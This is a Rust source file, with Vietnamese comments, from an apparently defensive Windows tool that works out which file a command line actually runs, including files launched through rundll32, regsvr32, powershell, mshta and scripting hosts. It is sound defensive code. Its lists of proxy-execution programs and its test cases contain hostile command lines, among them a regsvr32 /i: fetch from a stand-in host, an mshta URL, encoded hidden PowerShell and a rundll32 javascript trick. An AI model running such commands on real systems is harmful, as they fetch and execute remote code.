//! Tìm file thật sự được chạy trong một dòng lệnh.

use super::ffi::*;
use super::reg::Key;
use super::sys::{Drives, SYS_DIR, cut_prefix, ext_of, from_ptr, win_dir};
use crate::engine::text::{among, file_name};
use std::collections::HashMap;

pub const STARTUP: Guid = Guid(0xB97D20BB, 0xF46A, 0x4C97, [0xBA, 0x10, 0x5E, 0x36, 0x08, 0x43, 0x08, 0x54]);
pub const COMMON_STARTUP: Guid = Guid(0x82A5EA35, 0xD9CD, 0x47C5, [0x96, 0x29, 0xE1, 0x5D, 0x2F, 0x71, 0x4E, 0x6E]);
pub const PROFILE: Guid = Guid(0x5E6C858F, 0x0E22, 0x4760, [0x9A, 0xFE, 0xEA, 0x33, 0x17, 0xB6, 0x71, 0x73]);
pub const LOCAL: Guid = Guid(0xF1B32785, 0x6FBA, 0x4FCF, [0x9D, 0x55, 0x7B, 0x8E, 0x7F, 0x15, 0x70, 0x91]);
pub const LOCAL_LOW: Guid = Guid(0xA520A1A4, 0x1780, 0x4FF6, [0xBD, 0x18, 0x16, 0x73, 0x43, 0xC5, 0xAF, 0x16]);
pub const ROAMING: Guid = Guid(0x3EB685DB, 0x65F9, 0x4CF6, [0xA0, 0x3A, 0xE3, 0xEF, 0x65, 0x72, 0x9F, 0x3D]);
pub const DOWNLOADS: Guid = Guid(0x374DE290, 0x123F, 0x4565, [0x91, 0x64, 0x39, 0xC4, 0x92, 0x5E, 0x46, 0x7B]);
pub const DESKTOP: Guid = Guid(0xB4BFCC3A, 0xDB2C, 0x424C, [0xB0, 0x29, 0x7F, 0xE9, 0x9A, 0x87, 0xC6, 0x41]);
pub const PUBLIC: Guid = Guid(0xDFDF76A2, 0xC82A, 0x4D63, [0x90, 0x6A, 0x56, 0x44, 0xAC, 0x45, 0x73, 0x85]);
pub const PROGRAM_DATA: Guid = Guid(0x62AB5D82, 0xFDC1, 0x4DC3, [0xA9, 0xDD, 0x07, 0x0D, 0x1D, 0x49, 0x5D, 0x97]);

/// Thư mục có sẵn của Windows. Trống nếu không hỏi được.
pub fn folder(id: &Guid) -> String {
    unsafe {
        let mut p = std::ptr::null_mut();
        let r = SHGetKnownFolderPath(id, 0, 0, &mut p);
        let s = if r == 0 { from_ptr(p) } else { String::new() };
        CoTaskMemFree(p.cast());
        s
    }
}

/// Nơi S-ware cất dữ liệu của mình. Trống nếu không hỏi được.
pub fn data_dir() -> String {
    let dir = folder(&LOCAL);
    if dir.is_empty() { dir } else { dir + r"\S-ware" }
}

pub struct Paths {
    pub drives: Drives,
    pub vars: HashMap<String, String>,
}

impl Paths {
    /// Chuẩn bị giá trị cho %SystemRoot%, %ProgramFiles%... Lấy từ Windows và HKLM, không lấy từ biến môi trường vì người
    /// dùng thường sửa được chúng.
    pub fn new() -> Paths {
        let win = win_dir();
        let mut p = Paths { drives: Drives::load(), vars: HashMap::new() };
        let mut put = |names: &[&str], v: String| {
            for n in names {
                p.vars.insert((*n).into(), v.clone());
            }
        };
        put(&["systemroot", "windir"], win.into());
        put(&["systemdrive"], win.get(..2).unwrap_or("").into());
        put(&["userprofile"], folder(&PROFILE));
        put(&["localappdata"], folder(&LOCAL));
        put(&["appdata"], folder(&ROAMING));
        if let Some(k) = Key::open(HKLM, r"SOFTWARE\Microsoft\Windows\CurrentVersion") {
            put(&["programfiles", "programw6432"], k.text("ProgramFilesDir"));
            put(&["programfiles(x86)"], k.text("ProgramFilesDir (x86)"));
            put(&["commonprogramfiles"], k.text("CommonFilesDir"));
        }
        if let Some(k) = Key::open(HKLM, r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList") {
            let dir = p.expand(&k.text("ProgramData"));
            p.vars.insert("programdata".into(), dir.clone());
            p.vars.insert("allusersprofile".into(), dir);
        }
        p
    }

    pub fn var(&self, name: &str) -> &str {
        self.vars.get(name).map_or("", |s| s)
    }

    pub fn expand(&self, mut s: &str) -> String {
        let mut out = String::new();
        while let Some(a) = s.find('%') {
            let Some(b) = s[a + 1..].find('%') else { break };
            let value = self.var(&s[a + 1..a + 1 + b].to_lowercase());
            if value.is_empty() {
                out.push_str(&s[..a + 1]);
                s = &s[a + 1..];
            } else {
                out.push_str(&s[..a]);
                out.push_str(value);
                s = &s[a + b + 2..];
            }
        }
        out + s
    }

    /// Lấy đường dẫn file chạy từ một dòng lệnh.
    pub fn program(&self, cmd: &str) -> String {
        let full = self.expand(cmd);
        let mut s = full.trim();
        if let Some(rest) = s.strip_prefix('"') {
            s = rest.split('"').next().unwrap_or("");
        } else {
            // Không có dấu ngoặc thì tên thư mục có thể chứa khoảng trắng, nên cắt ở phần đuôi file.
            let lower = s.to_ascii_lowercase();
            let ends = |at: &usize| matches!(s.as_bytes().get(*at), None | Some(b' ' | b','));
            let end = [".exe", ".cmd", ".bat", ".sys", ".dll", ".com"]
                .iter()
                .filter_map(|ext| lower.match_indices(ext).map(|(i, _)| i + ext.len()).find(ends))
                .min();
            s = match end {
                Some(end) => &s[..end],
                None => s.split(' ').next().unwrap_or(""),
            };
        }
        let win = win_dir();
        let s = s.strip_prefix(r"\??\").unwrap_or(s);
        let out = if let Some(rest) = cut_prefix(s, r"\systemroot\") {
            format!(r"{win}\{rest}")
        } else if cut_prefix(s, r"system32\").is_some() {
            format!(r"{win}\{s}")
        } else if !s.is_empty() && !s.contains(['\\', '/', ':']) {
            format!(r"{}\{s}", *SYS_DIR)
        } else {
            s.into()
        };
        out.replace('/', "\\")
    }

    /// File thật sự được chạy trong một dòng lệnh.
    pub fn target(&self, cmd: &str) -> Target {
        let mut path = self.program(cmd);
        if !path.is_empty() && ext_of(&path).is_empty() {
            path += ".exe"; // Windows tự thêm đuôi này khi chạy
        }
        let name = file_name(&path).to_lowercase();
        if !among(HOSTS, &name) {
            return Target { path, ..Default::default() };
        }
        let args = split_args(&self.expand(cmd));
        let file = match hosted(&name, args.get(1..).unwrap_or(&[])) {
            Some(f) if !f.is_empty() && !f.contains("://") => f,
            _ => return Target { path, via: name, inline: true },
        };
        let mut full = self.program(&format!("\"{file}\""));
        match ext_of(&full).as_str() {
            "" if name == "rundll32.exe" || name == "regsvr32.exe" => full += ".dll",
            ".exe" | ".com" => return Target { path, via: name, inline: true },
            _ => {}
        }
        // Các thư viện của Windows chuyên chạy hộ thứ khác, và kịch bản của Windows nhận lệnh qua tham số.
        if among(RELAYS, &file_name(&full).to_lowercase()) {
            return Target { path, via: name, inline: true };
        }
        Target { path: full, via: name, inline: false }
    }
}

/// via là trình chạy hộ, nếu có. inline nghĩa là không chỉ ra được đúng một file: lệnh viết thẳng, tải từ mạng, hoặc nhờ một
/// file hợp lệ chạy thứ khác.
#[derive(Debug, PartialEq, Default)]
pub struct Target {
    pub path: String,
    pub via: String,
    pub inline: bool,
}

/// Các chương trình chạy hộ thứ khác. Chữ ký của chúng luôn hợp lệ, nên nếu dừng ở đây thì mã độc chỉ cần chạy qua
/// powershell.exe là trông như một phần của Windows.
const HOSTS: &str = "rundll32.exe regsvr32.exe cmd.exe powershell.exe powershell_ise.exe pwsh.exe wscript.exe cscript.exe \
    mshta.exe msiexec.exe conhost.exe forfiles.exe installutil.exe regasm.exe regsvcs.exe msbuild.exe pcalua.exe wmic.exe \
    python.exe pythonw.exe node.exe java.exe javaw.exe autohotkey.exe";

const RELAYS: &str = "shell32.dll url.dll advpack.dll ieadvpack.dll ieframe.dll mshtml.dll pcwutl.dll setupapi.dll syssetup.dll \
    zipfldr.dll scrobj.dll shdocvw.dll desk.cpl dfshim.dll comsvcs.dll syncappvpublishingserver.vbs pubprn.vbs winrm.vbs";

/// File mà trình chạy hộ name sẽ chạy với các tham số args. None là không chỉ ra được đúng một file.
fn hosted(name: &str, mut args: &[String]) -> Option<String> {
    let is = |a: &str, list: &str| among(list, &a.to_lowercase());
    let option = |a: &str| a.starts_with(['/', '-']);
    match name {
        // Dạng "thư viện.dll,Hàm tham số".
        "rundll32.exe" => {
            if args.first().is_some_and(|a| is(a, "/d")) {
                args = &args[1..];
            }
            Some(args.first()?.split(',').next()?.into())
        }
        // Chỉ nhận dạng "/c file.cmd" không kèm gì thêm: nối thêm lệnh vào sau thì file không nói lên hết.
        "cmd.exe" => {
            while args.len() > 1 && is(&args[0], "/d /q /c") {
                args = &args[1..];
            }
            match args {
                [a] if !a.contains(['&', '|', '<', '>', '^']) && matches!(ext_of(a).as_str(), ".cmd" | ".bat") => Some(a.clone()),
                _ => None,
            }
        }
        "regsvr32.exe" => {
            // Tham số /i: có thể trỏ tới một kịch bản trên mạng.
            if args.iter().any(|a| option(a) && cut_prefix(&a[1..], "i:").is_some()) {
                return None;
            }
            args.iter().rfind(|a| !option(a)).cloned()
        }
        "powershell.exe" | "pwsh.exe" => {
            while let Some(a) = args.first() {
                if is(a, "-file -f") {
                    return args.get(1).cloned();
                }
                let skip = if is(a, "-executionpolicy -ep -ex -windowstyle -w -version") {
                    2
                } else if is(a, "-noprofile -nop -noninteractive -nologo -noni -sta -mta") {
                    1
                } else {
                    return None;
                };
                args = args.get(skip..).unwrap_or(&[]);
            }
            None
        }
        "wscript.exe" | "cscript.exe" | "python.exe" | "pythonw.exe" | "node.exe" => {
            for a in args {
                if !option(a) {
                    return Some(a.clone());
                }
                if a == "-c" || a == "-e" || a == "-m" {
                    return None;
                }
            }
            None
        }
        _ => None,
    }
}

/// Tách dòng lệnh theo dấu cách, giữ nguyên phần trong dấu ngoặc kép.
pub fn split_args(s: &str) -> Vec<String> {
    let mut out = vec![];
    let (mut one, mut quoted, mut any) = (String::new(), false, false);
    for c in s.chars() {
        match c {
            '"' => (quoted, any) = (!quoted, true),
            ' ' | '\t' if !quoted => {
                if std::mem::take(&mut any) {
                    out.push(std::mem::take(&mut one));
                }
            }
            c => {
                one.push(c);
                any = true;
            }
        }
    }
    if any {
        out.push(one);
    }
    out
}

#[cfg(test)]
pub fn sample() -> Paths {
    let vars = [("systemroot", win_dir()), ("windir", win_dir()), ("programfiles", r"C:\Program Files")];
    Paths { drives: Drives::default(), vars: vars.map(|(k, v)| (k.into(), v.into())).into() }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn command_paths() {
        let (win, sys) = (win_dir(), &*SYS_DIR);
        for (cmd, want) in [
            (r#""C:\Program Files\A B\a.exe" --chay ngam"#, r"C:\Program Files\A B\a.exe".into()),
            (r"C:\Program Files\A B\a.exe --file x.exe", r"C:\Program Files\A B\a.exe".into()),
            (r"%SystemRoot%\system32\svchost.exe -k netsvcs", format!(r"{win}\system32\svchost.exe")),
            ("%ProgramFiles%/x/y.exe /s", r"C:\Program Files\x\y.exe".into()),
            (r"%LaLung%\a.exe", r"%LaLung%\a.exe".into()),
            (r"\??\C:\x\y.exe", r"C:\x\y.exe".into()),
            (r"\SystemRoot\System32\drivers\a.sys", format!(r"{win}\System32\drivers\a.sys")),
            (r"system32\drivers\a.sys", format!(r"{win}\system32\drivers\a.sys")),
            (r"rundll32.exe C:\x\a.dll,Chay", format!(r"{sys}\rundll32.exe")),
            (r"C:\thu.exemuc\a.exe", r"C:\thu.exemuc\a.exe".into()),
            (r"C:\İİİ\đường dẫn\a.exe -x", r"C:\İİİ\đường dẫn\a.exe".into()),
            ("100% %", format!(r"{sys}\100%")),
            ("", String::new()),
        ] {
            assert_eq!(sample().program(cmd), want, "{cmd}");
        }
    }

    #[test]
    fn through_host() {
        let sys = &*SYS_DIR;
        for (cmd, path, via, inline) in [
            (r#""C:\Program Files\X\x.exe" /tray"#, r"C:\Program Files\X\x.exe", "", false),
            (r"%windir%\system32\rundll32.exe bfe.dll,BfeOnServiceStartTypeChange", "*bfe.dll", "rundll32.exe", false),
            (r"%windir%\system32\rundll32.exe /d acproxy.dll,PerformAutochkOperations", "*acproxy.dll", "rundll32.exe", false),
            (r"rundll32.exe C:\Users\a\x.dll,Run", r"C:\Users\a\x.dll", "rundll32.exe", false),
            (r"rundll32.exe shell32.dll,ShellExec_RunDLL C:\Users\a\x.exe", "*rundll32.exe", "rundll32.exe", true),
            (r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ""#, "*rundll32.exe", "rundll32.exe", true),
            (r"cmd.exe /d /c %windir%\system32\hpatchmonTask.cmd", "*hpatchmonTask.cmd", "cmd.exe", false),
            (r"cmd.exe /c %windir%\system32\a.cmd & C:\x.exe", "*cmd.exe", "cmd.exe", true),
            (r"cmd.exe /c start C:\x.exe", "*cmd.exe", "cmd.exe", true),
            (r#"powershell.exe -NoProfile -ExecutionPolicy Bypass -File "C:\My Scripts\a.ps1""#, r"C:\My Scripts\a.ps1", "powershell.exe", false),
            ("powershell -w hidden -enc SQBFAFgA", "*powershell.exe", "powershell.exe", true),
            ("mshta.exe http://x.example/a.hta", "*mshta.exe", "mshta.exe", true),
            ("regsvr32.exe /s /n /u /i:http://x.example/a.sct scrobj.dll", "*regsvr32.exe", "regsvr32.exe", true),
            (r"regsvr32.exe /s C:\Users\a\x.ocx", r"C:\Users\a\x.ocx", "regsvr32.exe", false),
            (r"wscript.exe //B C:\Users\a\x.vbs", r"C:\Users\a\x.vbs", "wscript.exe", false),
            (r#"wscript.exe SyncAppvPublishingServer.vbs "n; calc""#, "*wscript.exe", "wscript.exe", true),
            ("node.exe -e x.js", "*node.exe", "node.exe", true),
        ] {
            let got = sample().target(cmd);
            let path = path.strip_prefix('*').map_or(path.to_string(), |n| format!(r"{sys}\{n}"));
            assert!(got.path.eq_ignore_ascii_case(&path) && got.via == via && got.inline == inline, "{cmd}: {got:?}");
        }
    }
}
